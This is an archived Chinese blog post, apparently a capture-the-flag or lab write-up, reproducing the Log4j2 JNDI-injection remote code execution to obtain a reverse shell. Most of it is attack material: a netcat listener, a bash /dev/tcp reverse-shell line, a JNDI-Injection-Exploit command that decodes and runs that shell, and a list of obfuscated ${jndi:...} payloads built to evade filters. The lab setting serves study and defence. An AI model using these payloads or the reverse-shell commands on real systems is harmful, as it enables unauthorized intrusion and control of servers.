---
title: log4j2 反弹shell
author: shenghuo2
blog_name: shenghuo2's Blog
blog_url: https://blog.shenghuo2.top/
source_url: https://blog.shenghuo2.top/posts/44
published_at: '2022-02-28'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Hugo
- FixIt
- 知识
summary: 漏洞描述Apache Log4j 是 Apache 的一个开源项目，Apache Log4j2是一个基于Java的日志记录工具。该工具重写了Log4j框架，并且引入了大量丰富的特性。我们可以控制日志信息输送的目的地为控制台、文件、GUI组件等，通过定义每一条日志信息的级别，能够更加细致地控制日志的生成过程。该日志框架被...
license: 版权归原作者所有
content_hash: sha256:238e37bead21aeaa81b8057d028ea2c55ebe228737c8a315c5603d72bead1943
---

> **原文标题**：log4j2 反弹shell
> **作者 / 博客**：shenghuo2（[shenghuo2's Blog](https://blog.shenghuo2.top/)）
> **原文链接**：<https://blog.shenghuo2.top/posts/44>
> **发布日期**：2022-02-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

警告

本文最后更新于 2023-01-29，文中内容可能已过时。

## 漏洞描述

Apache Log4j 是 Apache 的一个开源项目，Apache Log4j2是一个基于Java的日志记录工具。该工具重写了Log4j框架，并且引入了大量丰富的特性。我们可以控制日志信息输送的目的地为控制台、文件、GUI组件等，通过定义每一条日志信息的级别，能够更加细致地控制日志的生成过程。该日志框架被大量用于业务系统开发，用来记录日志信息。

本次远程代码执行漏洞正是由于组件存在 Java JNDI 注入漏洞：当程序将用户输入的数据记录到日志时，攻击者通过构造特殊请求，来触发 Apache Log4j2 中间的远程代码执行漏洞，从而利用此漏洞在目标服务器上执行任意代码。

**影响版本** : Apache Log4j 2.x <= 2.14.1

## 环境准备

一台有公网IP的服务器，部署java8用于编译恶意class以及进行ldap/rmi转发
需要开放端口

## 复现

靶场来源https://hack.zkaq.cn/battle

[![环境](./images/01.webp)](https://file.shenghuo2.top/typecho/202204251647256.png?size=large)

先进行nc监听 `nc -lvp 7677`

然后将反弹shell进行base64编码

(冷知识：base64编码的意义其实是为了传输在常见系统中的不可见字符，也就是显示为乱码的那些字符)

```
bash -i >& /dev/tcp/ip/port<&2
```

然后使用`JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar`进行编译以及提供ldap服务

```
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "bash -c {echo,base编码内容}|{base64,-d}|{bash,-i}" -A "ip"
```

[![服务器](./images/02.webp)](https://file.shenghuo2.top/typecho/202204251648242.png?size=large)

根据环境进行poc的选用

**payload**

```
${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://127.0.0.1:1099/ass}
${${::-j}ndi:rmi://127.0.0.1:1099/ass}
${jndi:rmi://qweewq.qweewq.qweewq}
${${lower:jndi}:${lower:rmi}://qweewq.qweewq.qweewq/poc}
${${lower:${lower:jndi}}:${lower:rmi}://qweewq.qweewq.qweewq/poc}
${${lower:j}${lower:n}${lower:d}i:${lower:rmi}://qweewq.qweewq.qweewq/poc}
${${lower:j}${upper:n}${lower:d}${upper:i}:${lower:r}m${lower:i}}://xxxxxxx.xx/poc}
```

got shell

[![GG](./images/03.png)](https://file.shenghuo2.top/typecho/202204251647384.png?size=large)
